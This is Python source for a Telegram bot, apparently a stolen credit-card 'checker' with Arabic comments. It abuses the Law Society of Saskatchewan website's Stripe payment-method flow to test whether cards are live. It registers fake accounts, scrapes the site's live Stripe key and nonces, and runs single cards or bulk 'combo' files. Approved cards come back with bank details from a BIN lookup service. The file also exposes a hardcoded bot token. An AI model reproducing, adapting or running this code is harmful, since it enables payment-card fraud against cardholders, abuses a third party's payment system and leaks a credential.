import telebot
import time
import threading
from telebot import types
import requests, random, os, pickle, time, re
from bs4 import BeautifulSoup
from datetime import datetime
from urllib.parse import urlparse

# توكن البوت
token = os.environ.get("BOT_TOKEN", "8475406494:AAE9JBxZRb-O0K-DONj3nXtMlihvWwmjEz4")
bot = telebot.TeleBot(token, parse_mode="HTML")

# ايدي حسابك
admin = 1427023555
myid = ["1427023555"]
stop = {}
user_gateways = {}
stop_flags = {} 
stopuser = {}
command_usage = {}

mes = types.InlineKeyboardMarkup()
mes.add(types.InlineKeyboardButton(text="Start Checking", callback_data="start"))

@bot.message_handler(commands=["start"])
def handle_start(message):
    sent_message = bot.send_message(chat_id=message.chat.id, text="💥 Starting...")
    time.sleep(1)
    name = message.from_user.first_name
    bot.edit_message_text(chat_id=message.chat.id,
                          message_id=sent_message.message_id,
                          text=f"Hi {name}, Welcome To LawSociety Auth Checker",
                          reply_markup=mes)

@bot.callback_query_handler(func=lambda call: call.data == 'start')
def handle_start_button(call):
    name = call.from_user.first_name
    bot.send_message(call.message.chat.id, 
        '''- مرحباً بك في بوت فحص LawSociety Auth ✅

للفحص اليدوي [/chk] و للكومبو فقط ارسل الملف.

اختر نوع الفحص وسيبدأ البوت بأعطائك افضل النتائج @tbfii''')
    bot.edit_message_text(chat_id=call.message.chat.id,
                          message_id=call.message.message_id,
                          text=f"Hi {name}, Welcome To LawSociety Auth Checker",
                          reply_markup=mes)

# === بوابة lawsociety.sk.ca ===
def check_gateway(ccx):
    try:
        ccx = ccx.strip()
        n = ccx.split("|")[0]
        mm = ccx.split("|")[1]
        yy = ccx.split("|")[2]
        cvc = ccx.split("|")[3].strip()
        if len(yy) == 4:
            yy = yy[2:]
        
        url = "https://www.lawsociety.sk.ca"
        pa = urlparse(url)
        urll = f"{pa.scheme}://{pa.netloc}"
        
        r = requests.Session()
        email = f"userjajaj{random.randint(1000,9999)}@gmail.com"
        
        headers = {
            'authority': 'www.lawsociety.sk.ca',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        # 1. الحصول على nonce التسجيل
        response = r.get(f'{urll}/my-account/add-payment-method/', headers=headers, timeout=15)
        reg_match = re.search(r'name="woocommerce-register-nonce" value="(.*?)"', response.text)
        if not reg_match:
            return "❌ Nonce Not Found"
        reg_nonce = reg_match.group(1)

        # 2. التسجيل
        data = {
            'email': email,
            'wc_order_attribution_user_agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'woocommerce-register-nonce': reg_nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'register': 'Register',
        }
        response = r.post(f'{urll}/my-account/add-payment-method/', headers=headers, data=data, timeout=15)

        if ' An account is already registered with' in response.text:
            # إذا كان الحساب موجوداً، نحاول المتابعة أو نعتبره خطأ بسيطاً
            pass
        
        # 3. استخراج pk_live و addnonce
        response = r.get(f'{urll}/my-account/add-payment-method/', headers=headers, timeout=15)
        pk_match = re.search(r'(pk_live_[a-zA-Z0-9]+)', response.text)
        if not pk_match:
            return "❌ PK Not Found"
        pk_live = pk_match.group(1)
        
        try:
            addnonce = response.text.split('"createAndConfirmSetupIntentNonce":"')[1].split('"')[0]
        except IndexError:
            return "❌ Ajax Nonce Not Found"
        
        # 4. إنشاء Payment Method
        stripe_headers = {
            'authority': 'api.stripe.com',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        stripe_data = f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_year]=20{yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][postal_code]=10090&billing_details[address][country]=US&payment_user_agent=stripe.js%2Ffd4fde14f8%3B+stripe-js-v3%2Ffd4fde14f8%3B+payment-element%3B+deferred-intent&key={pk_live}'
        
        stripe_resp = r.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=stripe_data, timeout=15)
        stripe_json = stripe_resp.json()
        
        if 'id' not in stripe_json:
            error_msg = stripe_json.get('error', {}).get('message', 'PM Failed')
            return f"❌ {error_msg}"
        
        payment_id = stripe_json['id']
        
        # 5. تأكيد البطاقة
        ajax_headers = {
            'authority': 'www.lawsociety.sk.ca',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        ajax_data = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': addnonce,
        }
        
        final_resp = r.post(f'{urll}/wp-admin/admin-ajax.php', headers=ajax_headers, data=ajax_data, timeout=15)
        
        if '"success":true' in final_resp.text:
            return "Approved"
        elif 'Your card was declined.' in final_resp.text:
            return "Your card was declined."
        else:
            try:
                error_match = re.search(r'"message":"(.*?)"', final_resp.text)
                if error_match:
                    return error_match.group(1)
            except:
                pass
            return "Declined"
            
    except Exception as e:
        return f"Error: {str(e)[:50]}"

def reg(cc):
    regex = r'\d+'
    matches = re.findall(regex, cc)
    match = ''.join(matches)
    n = match[:16]
    mm = match[16:18]
    yy = match[18:20]
    if yy == '20':
        yy = match[18:22]
        if n.startswith("3"):
            cvc = match[22:26]
        else:
            cvc = match[22:25]
    else:
        if n.startswith("3"):
            cvc = match[20:24]
        else:
            cvc = match[20:23]
    cc = f"{n}|{mm}|{yy}|{cvc}"
    if not re.match(r'^\d{15,16}$', n):
        return
    if not re.match(r'^\d{3,4}$', cvc):
        return
    return cc

@bot.message_handler(func=lambda message: message.text.lower().startswith('.chk') or message.text.lower().startswith('/chk'))
def my_ali4(message):
    name = message.from_user.first_name
    idt = message.from_user.id
    try:
        command_usage[idt]['last_time']
    except:
        command_usage[idt] = {'last_time': datetime.now()}
    
    if command_usage[idt]['last_time'] is not None:
        current_time = datetime.now()
        time_diff = (current_time - command_usage[idt]['last_time']).seconds
        if time_diff < 10:
            bot.reply_to(message, f"<b>Try again after {10-time_diff} seconds.</b>", parse_mode="HTML")
            return
    
    ko = (bot.reply_to(message, "- Wait checking your card ...").message_id)
    try:
        cc = message.reply_to_message.text
    except:
        cc = message.text
    cc = str(reg(cc))
    if cc == 'None':
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text='''<b>🚫 Oops!
Please ensure you enter the card details in the correct format:
Card: XXXXXXXXXXXXXXXX|MM|YYYY|CVV</b>''', parse_mode="HTML")
        return
    
    start_time = time.time()
    try:
        command_usage[idt]['last_time'] = datetime.now()
        last = str(check_gateway(cc))
    except Exception as e:
        last = 'Error'
    
    end_time = time.time()
    execution_time = end_time - start_time
    
    status_text = 'Approved Auth! ✅' if 'Approved' in last else 'DECLINED! ❌'
    
    msg = f'''<strong>#LawSociety_Auth 🔥 [/chk]
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">ϟ</a>] 𝐂𝐚𝐫𝐝: <code>{cc}</code>
[<a href="https://t.me/B ">ϟ</a>] 𝐒𝐭𝐚𝐭𝐮𝐬: <code>{status_text}</code>
[<a href="https://t.me/B ">ϟ</a>] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{last}</code>
- - - - - - - - - - - - - - - - - - - - - - -
{str(dato(cc[:6]))}
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">⌥</a>] 𝐓𝐢𝐦𝐞: <code>{execution_time:.2f}'s</code>
[<a href="https://t.me/B ">⌥</a>] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: <a href='tg://user?id={idt}'>{name}</a> []
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">⌤</a>] 𝐃𝐞𝐯 𝐛𝐲: <a href='tg://user?id=6052713305'>@tbfii</a> - 🍀</strong>'''

    bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=msg, parse_mode="HTML")

@bot.message_handler(content_types=('document'))
def GTA(message):
    user_id = str(message.from_user.id)
    bts = types.InlineKeyboardMarkup()
    soso = types.InlineKeyboardButton(text='LawSociety Auth', callback_data='ottpa2')
    bts.add(soso)
    bot.reply_to(message, 'Select the type of examination', reply_markup=bts)
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded = bot.download_file(file_info.file_path)
        filename = f"com{user_id}.txt"
        with open(filename, "wb") as f:
            f.write(downloaded)
    except Exception as e:
        bot.send_message(message.chat.id, f"Error downloading file: {e}")

@bot.callback_query_handler(func=lambda call: call.data == 'ottpa2')
def GTR(call):
    def my_ali():
        user_id = str(call.from_user.id)
        passs = 0
        basl = 0
        filename = f"com{user_id}.txt"
        bot.edit_message_text(chat_id=call.message.chat.id, message_id=call.message.message_id, text="- Please Wait Processing Your File ..")
        with open(filename, 'r') as file:
            lino = file.readlines()
            total = len(lino)
            stopuser.setdefault(user_id, {})['status'] = 'start'
            for cc in lino:
                if stopuser.get(user_id, {}).get('status') == 'stop':
                    bot.edit_message_text(
                        chat_id=call.message.chat.id,
                        message_id=call.message.message_id,
                        text=f'''The Has Stopped Checker LawSociety Auth. 🤓
        
Approved! : {passs}
Declined! : {basl}
Total! : {passs + basl} / {total}
Dev! : @tbfii''')
                    return

                try:
                    start_time = time.time()
                    last = str(check_gateway(cc))
                    end_time = time.time()
                    execution_time = end_time - start_time
                except Exception as e:
                    last = "ERROR"
                    execution_time = 0
                
                mes = types.InlineKeyboardMarkup(row_width=1)
                cm1 = types.InlineKeyboardButton(f"• {cc.strip()} •", callback_data='u8')
                status = types.InlineKeyboardButton(f"- Status! : {last} •", callback_data='u8')
                cm3 = types.InlineKeyboardButton(f"- Approved! ✅ : [ {passs} ] •", callback_data='x')
                cm4 = types.InlineKeyboardButton(f"- Declined! ❌ : [ {basl} ] •", callback_data='x')
                cm5 = types.InlineKeyboardButton(f"- Total! : [ {total} ] •", callback_data='x')
                stop_btn = types.InlineKeyboardButton("[ Stop Checher! ]", callback_data='stop')
                mes.add(cm1, status, cm3, cm4, cm5, stop_btn)

                bot.edit_message_text(
                    chat_id=call.message.chat.id,
                    message_id=call.message.message_id,
                    text=f'''- Checker To LawSociety Auth ☑️
- Time: {execution_time:.2f}s''',
                    reply_markup=mes
                )
                
                if 'Approved' in last:
                    passs += 1
                    cc_clean = reg(cc)
                    if cc_clean:
                        msg = f'''<strong>#LawSociety_Auth 🔥
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">ϟ</a>] 𝐂𝐚𝐫𝐝: <code>{cc_clean}</code>
[<a href="https://t.me/B ">ϟ</a>] 𝐒𝐭𝐚𝐭𝐮𝐬: <code>Approved Auth! ✅</code>
[<a href="https://t.me/B ">ϟ</a>] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{last}</code>
- - - - - - - - - - - - - - - - - - - - - - -
{str(dato(cc_clean[:6]))}
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">⌥</a>] 𝐓𝐢𝐦𝐞: <code>{execution_time:.2f}'s</code>
[<a href="https://t.me/B ">⌥</a>] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: <a href='tg://user?id={call.from_user.id}'>{call.from_user.first_name}</a> []
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B ">⌤</a>] 𝐃𝐞𝐯 𝐛𝐲: <a href='tg://user?id=6052713305'>@tbfii</a> - 🍀</strong>'''
                        bot.send_message(call.from_user.id, msg, parse_mode="HTML")
                else:
                    basl += 1
                time.sleep(7)

        bot.edit_message_text(
            chat_id=call.message.chat.id, 
            message_id=call.message.message_id,
            text=f'''The Inspection Was Completed By LawSociety Auth Pro. 🥳
    
Approved!: {passs}
Declined!: {basl}
Total!: {passs + basl}
Dev!: @tbfii''')
                    
    my_thread = threading.Thread(target=my_ali)
    my_thread.start()                

@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
    uid = str(call.from_user.id) 
    stopuser.setdefault(uid, {})['status'] = 'stop'
    try:
        bot.answer_callback_query(call.id, "Stopped ✅")
    except:
        pass

def dato(zh):
    try:
        api_url = requests.get(f"https://bins.antipublic.cc/bins/{zh}").json()
        brand = api_url.get("brand", "N/A")
        card_type = api_url.get("type", "N/A")
        level = api_url.get("level", "N/A")
        bank = api_url.get("bank", "N/A")
        country_name = api_url.get("country_name", "N/A")
        country_flag = api_url.get("country_flag", "N/A")
        mn = f'''[<a href="https://t.me/l ">ϟ</a>] 𝐁𝐢𝐧: <code>{brand} - {card_type} - {level}</code>
[<a href="https://t.me/l ">ϟ</a>] 𝐁𝐚𝐧𝐤: <code>{bank} - {country_flag}</code>
[<a href="https://t.me/l ">ϟ</a>] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: <code>{country_name} [ {country_flag} ]</code>'''
        return mn
    except Exception as e:
        return 'No info'

if __name__ == "__main__":
    print('- Bot was run ..')
    while True:
        try:
            bot.infinity_polling(none_stop=True)
        except Exception as e:
            print(f'- Was error : {e}')
            time.sleep(5)
